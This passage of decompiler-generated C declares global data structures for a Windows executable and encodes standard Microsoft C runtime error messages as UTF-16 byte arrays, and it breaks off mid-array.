#define byte_410974 data_40e1b0.byte_410974
#define byte_410980 data_40e1b0.byte_410980
#define byte_41098c data_40e1b0.byte_41098c
#define byte_410998 data_40e1b0.byte_410998
#define byte_4109a4 data_40e1b0.byte_4109a4
#define byte_4109b0 data_40e1b0.byte_4109b0
#define byte_4109bc data_40e1b0.byte_4109bc
#define byte_4109c8 data_40e1b0.byte_4109c8
#define byte_4109d4 data_40e1b0.byte_4109d4
#define byte_4109e0 data_40e1b0.byte_4109e0
#define byte_4109ec data_40e1b0.byte_4109ec
#define byte_4109f8 data_40e1b0.byte_4109f8
#define byte_410a04 data_40e1b0.byte_410a04
#define byte_410a10 data_40e1b0.byte_410a10
#define byte_410a1c data_40e1b0.byte_410a1c
#define byte_410a28 data_40e1b0.byte_410a28
#define byte_410a34 data_40e1b0.byte_410a34
#define byte_410a40 data_40e1b0.byte_410a40
#define byte_410a50 data_40e1b0.byte_410a50
#define byte_410a60 data_40e1b0.byte_410a60
#define byte_410a70 data_40e1b0.byte_410a70
#define byte_410a7c data_40e1b0.byte_410a7c
#define byte_410a88 data_40e1b0.byte_410a88
#define byte_410a94 data_40e1b0.byte_410a94
#define byte_410aa0 data_40e1b0.byte_410aa0
#define byte_410aac data_40e1b0.byte_410aac
#define byte_410ab8 data_40e1b0.byte_410ab8
#define byte_410ac4 data_40e1b0.byte_410ac4
#define byte_410ad0 data_40e1b0.byte_410ad0
#define byte_410ae0 data_40e1b0.byte_410ae0
#define byte_410af0 data_40e1b0.byte_410af0
#define byte_410b00 data_40e1b0.byte_410b00
#define byte_410b10 data_40e1b0.byte_410b10
#define byte_410b20 data_40e1b0.byte_410b20
#define byte_410b30 data_40e1b0.byte_410b30
#define byte_410b3c data_40e1b0.byte_410b3c
#define byte_410b54 data_40e1b0.byte_410b54
#define byte_410b6c data_40e1b0.byte_410b6c
#define byte_410b84 data_40e1b0.byte_410b84
#define byte_410b9c data_40e1b0.byte_410b9c
#define byte_410ba8 data_40e1b0.byte_410ba8
#define byte_410bb4 data_40e1b0.byte_410bb4
#define byte_410bc0 data_40e1b0.byte_410bc0
#define byte_410bd0 data_40e1b0.byte_410bd0
#define byte_410bdc data_40e1b0.byte_410bdc
#define byte_410be8 data_40e1b0.byte_410be8
#define byte_410bf4 data_40e1b0.byte_410bf4
#define byte_410c00 data_40e1b0.byte_410c00
#define byte_410c0c data_40e1b0.byte_410c0c
#define byte_410c18 data_40e1b0.byte_410c18
#define byte_410c24 data_40e1b0.byte_410c24
#define byte_410c30 data_40e1b0.byte_410c30
#define byte_410c48 data_40e1b0.byte_410c48
#define byte_410c60 data_40e1b0.byte_410c60
#define byte_410c6c data_40e1b0.byte_410c6c
#define byte_410c78 data_40e1b0.byte_410c78
#define byte_410c88 data_40e1b0.byte_410c88
#define byte_410c98 data_40e1b0.byte_410c98
#define byte_410ca4 data_40e1b0.byte_410ca4
#define byte_410cb0 data_40e1b0.byte_410cb0
#define byte_410cbc data_40e1b0.byte_410cbc
#define byte_410cc8 data_40e1b0.byte_410cc8
#define byte_410cd4 data_40e1b0.byte_410cd4
#define byte_410d60 data_40e1b0.byte_410d60
#define byte_410e28 data_40e1b0.byte_410e28
#define byte_410f60 data_40e1b0.byte_410f60
extern int dword_412000;
struct data_412008 { // next to each other, as in the program
  int dword_412008[89];
  unsigned __int8 unnamed_41216c[4];
};
#define dword_412008 data_412008.dword_412008
#define unk_41200c (*(int (*)[89])((char *)&data_412008 + 4))
struct data_412170 { // next to each other, as in the program
  unsigned __int8 byte_412170[4];
  unsigned __int8 byte_412174[4];
  void *off_412178[1]; // its end is not proven
  unsigned __int8 more_41217c[4];
  void *more_412180[1];
  unsigned __int8 more_412184[628];
  void *more_4123f8[2];
  int dword_412400;
  unsigned __int8 unnamed_412404[4];
  unsigned __int8 byte_412408[64];
  int dword_412448;
  unsigned __int8 unnamed_41244c[4];
  int dword_412450[72]; // its end is not proven
  unsigned __int8 byte_412570[257];
  unsigned __int8 unnamed_412671[7];
  unsigned __int8 byte_412678[256];
  unsigned __int8 byte_412778[544];
  unsigned __int8 byte_412998[4];
  int dword_41299c;
  unsigned __int8 byte_4129a0[243];
  unsigned __int8 unnamed_412a93[1];
  unsigned __int8 byte_412a94[4];
  void *off_412a98[43];
  unsigned __int8 more_412b44[8];
  void *more_412b4c[44];
  int dword_412bfc;
  unsigned __int8 byte_412c00[36];
  void *more_412c24[1];
  unsigned __int8 more_412c28[12];
  void *more_412c34[1];
  unsigned __int8 more_412c38[12];
  void *more_412c44[1];
  unsigned __int8 more_412c48[12];
  void *more_412c54[1];
  unsigned __int8 more_412c58[12];
  void *more_412c64[1];
  unsigned __int8 more_412c68[28];
  void *more_412c84[1];
  unsigned __int8 more_412c88[8];
  void *more_412c90[4];
  unsigned __int8 more_412ca0[24];
  int dword_412cb8;
  int dword_412cbc[10];
  unsigned __int8 unnamed_412ce4[12];
  int dword_412cf0;
  unsigned __int8 unnamed_412cf4[4];
  void *more_412cf8[1];
  unsigned __int8 byte_412cfc[4]; // its end is not proven
  int dword_412d00;
  int dword_412d04;
  int dword_412d08;
  int dword_412d0c;
  int dword_412d10;
  int dword_412d14;
  int dword_412d18;
  int dword_412d1c;
  int dword_412d20;
  int dword_412d24;
  unsigned __int8 unnamed_412d28[8];
  int dword_412d30;
  int dword_412d34;
  int dword_412d38;
  int dword_412d3c;
  int dword_412d40;
  int dword_412d44;
  int dword_412d48;
  int dword_412d4c;
  unsigned __int8 byte_412d50[4];
  void *more_412d54[2];
  unsigned __int8 more_412d5c[8];
  int dword_412d64;
  int dword_412d68;
  int dword_412d6c;
  unsigned __int8 unnamed_412d70[16];
  void *more_412d80[1];
  unsigned __int8 more_412d84[12];
  int dword_412d90;
};
extern struct data_412170 data_412170;
#define byte_412170 data_412170.byte_412170
#define byte_412174 data_412170.byte_412174
#define off_412178 data_412170.off_412178
#define dword_412400 data_412170.dword_412400
#define byte_412408 data_412170.byte_412408
#define dword_412448 data_412170.dword_412448
#define dword_412450 data_412170.dword_412450
#define byte_412570 data_412170.byte_412570
#define byte_412678 data_412170.byte_412678
#define byte_412778 data_412170.byte_412778
#define byte_412998 data_412170.byte_412998
#define dword_41299c data_412170.dword_41299c
#define byte_4129a0 data_412170.byte_4129a0
#define byte_412a94 data_412170.byte_412a94
#define off_412a98 data_412170.off_412a98
#define dword_412bfc data_412170.dword_412bfc
#define byte_412c00 data_412170.byte_412c00
#define dword_412cb8 data_412170.dword_412cb8
#define dword_412cbc data_412170.dword_412cbc
#define dword_412cf0 data_412170.dword_412cf0
#define byte_412cfc data_412170.byte_412cfc
#define dword_412d00 data_412170.dword_412d00
#define dword_412d04 data_412170.dword_412d04
#define dword_412d08 data_412170.dword_412d08
#define dword_412d0c data_412170.dword_412d0c
#define dword_412d10 data_412170.dword_412d10
#define dword_412d14 data_412170.dword_412d14
#define dword_412d18 data_412170.dword_412d18
#define dword_412d1c data_412170.dword_412d1c
#define dword_412d20 data_412170.dword_412d20
#define dword_412d24 data_412170.dword_412d24
#define dword_412d30 data_412170.dword_412d30
#define dword_412d34 data_412170.dword_412d34
#define dword_412d38 data_412170.dword_412d38
#define dword_412d3c data_412170.dword_412d3c
#define dword_412d40 data_412170.dword_412d40
#define dword_412d44 data_412170.dword_412d44
#define dword_412d48 data_412170.dword_412d48
#define dword_412d4c data_412170.dword_412d4c
#define byte_412d50 data_412170.byte_412d50
#define dword_412d64 data_412170.dword_412d64
#define dword_412d68 data_412170.dword_412d68
#define dword_412d6c data_412170.dword_412d6c
#define dword_412d90 data_412170.dword_412d90
#define unk_4129a4 (*(_BYTE *)((char *)&data_412170 + 2100))
#define unk_4129b0 (*(unsigned __int8 (*)[592])((char *)&data_412170 + 2112))
#define unk_412cc0 (*(int *)((char *)&data_412170 + 2896))
#define unk_412cc4 (*(int *)((char *)&data_412170 + 2900))
#define unk_412cc8 (*(int *)((char *)&data_412170 + 2904))
#define unk_412ccc (*(int *)((char *)&data_412170 + 2908))
#define unk_412cd0 (*(int *)((char *)&data_412170 + 2912))
#define unk_412cd4 (*(int *)((char *)&data_412170 + 2916))
#define unk_412cd8 (*(int *)((char *)&data_412170 + 2920))
#define unk_412cdc (*(int *)((char *)&data_412170 + 2924))
#define unk_412ce0 (*(int *)((char *)&data_412170 + 2928))
extern int dword_4130f0;
extern int dword_413140;
struct data_413458 { // next to each other, as in the program
  int dword_413458[64];
  unsigned __int8 byte_413558[204];
  unsigned __int8 byte_413624[56];
  unsigned __int8 byte_41365c;
  unsigned __int8 unnamed_41365d[3];
  int dword_413660;
  unsigned __int8 unnamed_413664[4];
  unsigned __int8 byte_413668[50];
  unsigned __int8 byte_41369a[520];
  unsigned __int16 word_4138a2;
  unsigned __int8 unnamed_4138a4[1004];
  int dword_413c90;
  int dword_413c94;
  int dword_413c98;
  unsigned __int8 unnamed_413c9c[4];
  unsigned __int8 byte_413ca0[336]; // its end is not proven
  int dword_413df0;
  int dword_413df4;
  int dword_413df8;
  unsigned __int16 word_413dfc[5];
  unsigned __int8 unnamed_413e06[2];
  int dword_413e08;
  int dword_413e0c;
  int dword_413e10;
  int dword_413e14;
  int dword_413e18;
  int dword_413e1c;
  int dword_413e20;
  int dword_413e24;
  unsigned __int8 unnamed_413e28[4];
  int dword_413e2c;
};
#define dword_413458 data_413458.dword_413458
#define byte_413558 data_413458.byte_413558
#define byte_413624 data_413458.byte_413624
#define byte_41365c data_413458.byte_41365c
#define dword_413660 data_413458.dword_413660
#define byte_413668 data_413458.byte_413668
#define byte_41369a data_413458.byte_41369a
#define word_4138a2 data_413458.word_4138a2
#define dword_413c90 data_413458.dword_413c90
#define dword_413c94 data_413458.dword_413c94
#define dword_413c98 data_413458.dword_413c98
#define byte_413ca0 data_413458.byte_413ca0
#define dword_413df0 data_413458.dword_413df0
#define dword_413df4 data_413458.dword_413df4
#define dword_413df8 data_413458.dword_413df8
#define word_413dfc data_413458.word_413dfc
#define dword_413e08 data_413458.dword_413e08
#define dword_413e0c data_413458.dword_413e0c
#define dword_413e10 data_413458.dword_413e10
#define dword_413e14 data_413458.dword_413e14
#define dword_413e18 data_413458.dword_413e18
#define dword_413e1c data_413458.dword_413e1c
#define dword_413e20 data_413458.dword_413e20
#define dword_413e24 data_413458.dword_413e24
#define dword_413e2c data_413458.dword_413e2c
struct data_413e4c { // next to each other, as in the program
  unsigned __int8 byte_413e4c[4]; // its end is not proven
  unsigned __int8 byte_413e50[48]; // its end is not proven
  int dword_413e80;
  int dword_413e84;
  int dword_413e88;
  int dword_413e8c;
  int dword_413e90;
  int dword_413e94;
  int dword_413e98;
  int dword_413e9c;
  int dword_413ea0;
  int dword_413ea4;
  int dword_413ea8;
  int dword_413eac;
  int dword_413eb0;
  int dword_413eb4;
  int dword_413eb8;
  int dword_413ebc;
  int dword_413ec0;
  int dword_413ec4;
  int dword_413ec8;
  int dword_413ecc;
  int dword_413ed0;
  int dword_413ed4;
  int dword_413ed8;
  int dword_413edc;
  int dword_413ee0;
  int dword_413ee4;
  int dword_413ee8;
  int dword_413eec;
  int dword_413ef0;
  int dword_413ef4;
  int dword_413ef8;
  int dword_413efc;
  int dword_413f00;
  int dword_413f04;
  unsigned int dword_413f08;
  unsigned __int8 unnamed_413f0c[4];
  int dword_413f10;
  int dword_413f14;
  int dword_413f18;
  int dword_413f1c;
};
extern struct data_413e4c data_413e4c;
#define byte_413e4c data_413e4c.byte_413e4c
#define byte_413e50 data_413e4c.byte_413e50
#define dword_413e80 data_413e4c.dword_413e80
#define dword_413e84 data_413e4c.dword_413e84
#define dword_413e88 data_413e4c.dword_413e88
#define dword_413e8c data_413e4c.dword_413e8c
#define dword_413e90 data_413e4c.dword_413e90
#define dword_413e94 data_413e4c.dword_413e94
#define dword_413e98 data_413e4c.dword_413e98
#define dword_413e9c data_413e4c.dword_413e9c
#define dword_413ea0 data_413e4c.dword_413ea0
#define dword_413ea4 data_413e4c.dword_413ea4
#define dword_413ea8 data_413e4c.dword_413ea8
#define dword_413eac data_413e4c.dword_413eac
#define dword_413eb0 data_413e4c.dword_413eb0
#define dword_413eb4 data_413e4c.dword_413eb4
#define dword_413eb8 data_413e4c.dword_413eb8
#define dword_413ebc data_413e4c.dword_413ebc
#define dword_413ec0 data_413e4c.dword_413ec0
#define dword_413ec4 data_413e4c.dword_413ec4
#define dword_413ec8 data_413e4c.dword_413ec8
#define dword_413ecc data_413e4c.dword_413ecc
#define dword_413ed0 data_413e4c.dword_413ed0
#define dword_413ed4 data_413e4c.dword_413ed4
#define dword_413ed8 data_413e4c.dword_413ed8
#define dword_413edc data_413e4c.dword_413edc
#define dword_413ee0 data_413e4c.dword_413ee0
#define dword_413ee4 data_413e4c.dword_413ee4
#define dword_413ee8 data_413e4c.dword_413ee8
#define dword_413eec data_413e4c.dword_413eec
#define dword_413ef0 data_413e4c.dword_413ef0
#define dword_413ef4 data_413e4c.dword_413ef4
#define dword_413ef8 data_413e4c.dword_413ef8
#define dword_413efc data_413e4c.dword_413efc
#define dword_413f00 data_413e4c.dword_413f00
#define dword_413f04 data_413e4c.dword_413f04
#define dword_413f08 data_413e4c.dword_413f08
#define dword_413f10 data_413e4c.dword_413f10
#define dword_413f14 data_413e4c.dword_413f14
#define dword_413f18 data_413e4c.dword_413f18
#define dword_413f1c data_413e4c.dword_413f1c
struct data_413f40 { // next to each other, as in the program
  unsigned __int8 byte_413f40[4096]; // its end is not proven
  int dword_414f40;
  int dword_414f44;
  int dword_414f48;
};
extern struct data_413f40 data_413f40;
#define byte_413f40 data_413f40.byte_413f40
#define dword_414f40 data_413f40.dword_414f40
#define dword_414f44 data_413f40.dword_414f44
#define dword_414f48 data_413f40.dword_414f48
struct data_40d158 data_40d158 = {
  {(void *)&dword_4130f0, (void *)&dword_413140},
  "(null)",
  {40, 0, 110, 0, 117, 0, 108, 0, 108, 0, 41, 0, 0, 0, 0, 0, 6, 0, 0, 6, 0, 1, 0, 0, 16, 0, 3, 6, 0, 6, 2, 16, 4, 69, 69, 69, 5, 5, 5, 5, 5, 53, 
  48, 0, 80, 0, 0, 0, 0, 40, 32, 56, 80, 88, 7, 8, 0, 55, 48, 48, 87, 80, 7, 0, 0, 32, 32, 8, 0, 0, 0, 0, 8, 96, 104, 96, 96, 96, 96, 0, 0, 
  120, 112, 120, 120, 120, 120, 8, 7, 8, 0, 0, 7, 0, 8, 8, 8, 0, 0, 8, 0, 8, 0, 7, 8},
  {5, 0, 0, 192, 11, 0, 0, 0, 0, 0, 0, 0, 29, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 0, 150, 0, 0, 192, 4, 0, 0, 0, 0, 0, 0, 0, 141, 0, 0, 192, 8, 0, 
  0, 0, 0, 0, 0, 0, 142, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 143, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 144, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 
  145, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 146, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 147, 0, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 180, 2, 0, 192, 8, 0, 
  0, 0, 0, 0, 0, 0, 181, 2, 0, 192, 8, 0, 0, 0, 0, 0, 0, 0, 12, 0, 0, 0, 144, 0, 0, 0, 3, 0, 0, 0, 9, 0, 0, 0, 109, 0, 115, 0, 99, 0, 111, 0, 
  114, 0, 101, 0, 101, 0, 46, 0, 100, 0, 108, 0, 108, 0, 0, 0, 67, 111, 114, 69, 120, 105, 116, 80, 114, 111, 99, 101, 115, 115},
  {2, (int)(void *)&byte_40d358, 8, (int)(void *)&byte_40d3b8, 9, (int)(void *)&byte_40d410, 10, (int)(void *)&byte_40d468, 16, 
  (int)(void *)&byte_40d4b0, 17, (int)(void *)&byte_40d508, 18, (int)(void *)&byte_40d568, 19, (int)(void *)&byte_40d5b0, 24, 
  (int)(void *)&byte_40d608, 25, (int)(void *)&byte_40d678, 26, (int)(void *)&byte_40d6c8, 27, (int)(void *)&byte_40d738, 28, 
  (int)(void *)&byte_40d7a8, 30, (int)(void *)&byte_40d7f4, 31, (int)(void *)&byte_40d838, 32, (int)(void *)&byte_40d900, 33, 
  (int)(void *)&byte_40d968, 34, (int)(void *)&byte_40db58, 120, (int)(void *)&byte_40dbc0, 121, (int)(void *)&byte_40dbe0, 122, 
  (int)(void *)&byte_40dbfc, 252, (int)(void *)&byte_40dc18, 255},
  {(void *)&byte_40dc20},
  {82, 0, 54, 0, 48, 0, 48, 0, 50, 0, 13, 0, 10, 0, 45, 0, 32, 0, 102, 0, 108, 0, 111, 0, 97, 0, 116, 0, 105, 0, 110, 0, 103, 0, 32, 0, 112, 0, 
  111, 0, 105, 0, 110, 0, 116, 0, 32, 0, 115, 0, 117, 0, 112, 0, 112, 0, 111, 0, 114, 0, 116, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 108, 0, 
  111, 0, 97, 0, 100, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 48, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 97, 0, 114, 0, 103, 0, 117, 0, 109, 0, 101, 0, 110, 0, 
  116, 0, 115, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 48, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 101, 0, 110, 0, 118, 0, 105, 0, 114, 0, 111, 0, 110, 0, 
  109, 0, 101, 0, 110, 0, 116, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 97, 0, 98, 0, 111, 0, 114, 0, 116, 0, 40, 0, 41, 0, 32, 0, 104, 0, 97, 0, 115, 
  0, 32, 0, 98, 0, 101, 0, 101, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 100, 
  0, 97, 0, 116, 0, 97, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 109, 0, 117, 0, 108, 0, 116, 0, 105, 0, 116, 0, 104, 0, 114, 0, 101, 0, 97, 0, 100, 0, 32, 0, 108, 0, 111, 0, 99, 0, 107, 0, 32, 0, 
  101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 101, 0, 120, 0, 112, 0, 101, 0, 99, 0, 116, 0, 101, 0, 100, 0, 
  32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 49, 0, 57, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  111, 0, 112, 0, 101, 0, 110, 0, 32, 0, 99, 0, 111, 0, 110, 0, 115, 0, 111, 0, 108, 0, 101, 0, 32, 0, 100, 0, 101, 0, 118, 0, 105, 0, 99, 0, 
  101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 52, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 95, 0, 111, 0, 110, 0, 101, 0, 120, 0, 105, 0, 116, 0, 47, 
  0, 97, 0, 116, 0, 101, 0, 120, 0, 105, 0, 116, 0, 32, 0, 116, 0, 97, 0, 98, 0, 108, 0, 101, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 53, 0, 13, 0, 10, 0, 45, 0, 32, 0, 112, 0, 117, 0, 114, 0, 101, 0, 32, 0, 118, 0, 105, 0, 114, 0, 116, 0, 117, 0, 
  97, 0, 108, 0, 32, 0, 102, 0, 117, 0, 110, 0, 99, 0, 116, 0, 105, 0, 111, 0, 110, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 54, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 115, 0, 116, 0, 100, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 55, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 119, 0, 105, 0, 111, 0, 32, 0, 105, 0, 
  110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 50, 0, 56, 0, 13, 0, 10, 0, 45, 0, 32, 0, 117, 0, 110, 0, 97, 0, 98, 0, 108, 0, 101, 0, 32, 0, 116, 0, 111, 0, 32, 0, 
  105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 32, 0, 104, 0, 101, 0, 97, 0, 112, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 48, 0, 13, 0, 10, 0, 45, 0, 32, 0, 67, 0, 82, 0, 84, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 105, 0, 110, 0, 
  105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 100, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 49, 0, 13, 0, 10, 0, 45, 0, 32, 0, 65, 0, 116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 
  32, 0, 105, 0, 110, 0, 105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 101, 0, 32, 0, 116, 0, 104, 0, 101, 0, 32, 0, 67, 0, 82, 0, 84, 
  0, 32, 0, 109, 0, 111, 0, 114, 0, 101, 0, 32, 0, 116, 0, 104, 0, 97, 0, 110, 0, 32, 0, 111, 0, 110, 0, 99, 0, 101, 0, 46, 0, 10, 0, 84, 0, 
  104, 0, 105, 0, 115, 0, 32, 0, 105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 97, 0, 116, 0, 101, 0, 115, 0, 32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 
  0, 32, 0, 105, 0, 110, 0, 32, 0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 0, 97, 0, 112, 0, 112, 0, 108, 0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 
  111, 0, 110, 0, 46, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 50, 0, 13, 0, 10, 0, 45, 0, 32, 0, 110, 0, 111, 0, 116, 0, 32, 0, 101, 0, 110, 0, 111, 0, 117, 0, 103, 0, 104, 0, 
  32, 0, 115, 0, 112, 0, 97, 0, 99, 0, 101, 0, 32, 0, 102, 0, 111, 0, 114, 0, 32, 0, 108, 0, 111, 0, 99, 0, 97, 0, 108, 0, 101, 0, 32, 0, 105, 
  0, 110, 0, 102, 0, 111, 0, 114, 0, 109, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 51, 0, 13, 0, 10, 0, 45, 0, 32, 0, 65, 0, 116, 0, 116, 0, 101, 0, 109, 0, 112, 0, 116, 0, 32, 0, 116, 0, 111, 0, 
  32, 0, 117, 0, 115, 0, 101, 0, 32, 0, 77, 0, 83, 0, 73, 0, 76, 0, 32, 0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 102, 0, 114, 0, 111, 0, 109, 
  0, 32, 0, 116, 0, 104, 0, 105, 0, 115, 0, 32, 0, 97, 0, 115, 0, 115, 0, 101, 0, 109, 0, 98, 0, 108, 0, 121, 0, 32, 0, 100, 0, 117, 0, 114, 0, 
  105, 0, 110, 0, 103, 0, 32, 0, 110, 0, 97, 0, 116, 0, 105, 0, 118, 0, 101, 0, 32, 0, 99, 0, 111, 0, 100, 0, 101, 0, 32, 0, 105, 0, 110, 0, 
  105, 0, 116, 0, 105, 0, 97, 0, 108, 0, 105, 0, 122, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 10, 0, 84, 0, 104, 0, 105, 0, 115, 0, 32, 0, 
  105, 0, 110, 0, 100, 0, 105, 0, 99, 0, 97, 0, 116, 0, 101, 0, 115, 0, 32, 0, 97, 0, 32, 0, 98, 0, 117, 0, 103, 0, 32, 0, 105, 0, 110, 0, 32, 
  0, 121, 0, 111, 0, 117, 0, 114, 0, 32, 0, 97, 0, 112, 0, 112, 0, 108, 0, 105, 0, 99, 0, 97, 0, 116, 0, 105, 0, 111, 0, 110, 0, 46, 0, 32, 0, 
  73, 0, 116, 0, 32, 0, 105, 0, 115, 0, 32, 0, 109, 0, 111, 0, 115, 0, 116, 0, 32, 0, 108, 0, 105, 0, 107, 0, 101, 0, 108, 0, 121, 0, 32, 0, 
  116, 0, 104, 0, 101, 0, 32, 0, 114, 0, 101, 0, 115, 0, 117, 0, 108, 0, 116, 0, 32, 0, 111, 0, 102, 0, 32, 0, 99, 0, 97, 0, 108, 0, 108, 0, 
  105, 0, 110, 0, 103, 0, 32, 0, 97, 0, 110, 0, 32, 0, 77, 0, 83, 0, 73, 0, 76, 0, 45, 0, 99, 0, 111, 0, 109, 0, 112, 0, 105, 0, 108, 0, 101, 
  0, 100, 0, 32, 0, 40, 0, 47, 0, 99, 0, 108, 0, 114, 0, 41, 0, 32, 0, 102, 0, 117, 0, 110, 0, 99, 0, 116, 0, 105, 0, 111, 0, 110, 0, 32, 0, 
  102, 0, 114, 0, 111, 0, 109, 0, 32, 0, 97, 0, 32, 0, 110, 0, 97, 0, 116, 0, 105, 0, 118, 0, 101, 0, 32, 0, 99, 0, 111, 0, 110, 0, 115, 0, 
  116, 0, 114, 0, 117, 0, 99, 0, 116, 0, 111, 0, 114, 0, 32, 0, 111, 0, 114, 0, 32, 0, 102, 0, 114, 0, 111, 0, 109, 0, 32, 0, 68, 0, 108, 0, 
  108, 0, 77, 0, 97, 0, 105, 0, 110, 0, 46, 0, 13, 0, 10},
  {82, 0, 54, 0, 48, 0, 51, 0, 52, 0, 13, 0, 10, 0, 45, 0, 32, 0, 105, 0, 110, 0, 99, 0, 111, 0, 110, 0, 115, 0, 105, 0, 115, 0, 116, 0, 101, 0, 
  110, 0, 116, 0, 32, 0, 111, 0, 110, 0, 101, 0, 120, 0, 105, 0, 116, 0, 32, 0, 98, 0, 101, 0, 103, 0, 105, 0, 110, 0, 45, 0, 101, 0, 110, 0, 
  100, 0, 32, 0, 118, 0, 97, 0, 114, 0, 105, 0, 97, 0, 98, 0, 108, 0, 101, 0, 115, 0, 13, 0, 10},
  {68, 0, 79, 0, 77, 0, 65, 0, 73, 0, 78, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {83, 0, 73, 0, 78, 0, 71, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {84, 0, 76, 0, 79, 0, 83, 0, 83, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 13, 0, 10},
  {13, 0, 10},
  {114, 0, 117, 0, 110, 0, 116, 0, 105, 0, 109, 0, 101, 0, 32, 0, 101, 0, 114, 0, 114, 0, 111, 0, 114, 0, 32},
  {82, 0, 117, 0, 110, 0, 116, 0, 105, 0, 109, 0, 101, 0, 32, 0, 69, 0, 114, 0, 114, 0, 111, 0, 114, 0, 33, 0, 10, 0, 10, 0, 80, 0, 114, 0, 111, 
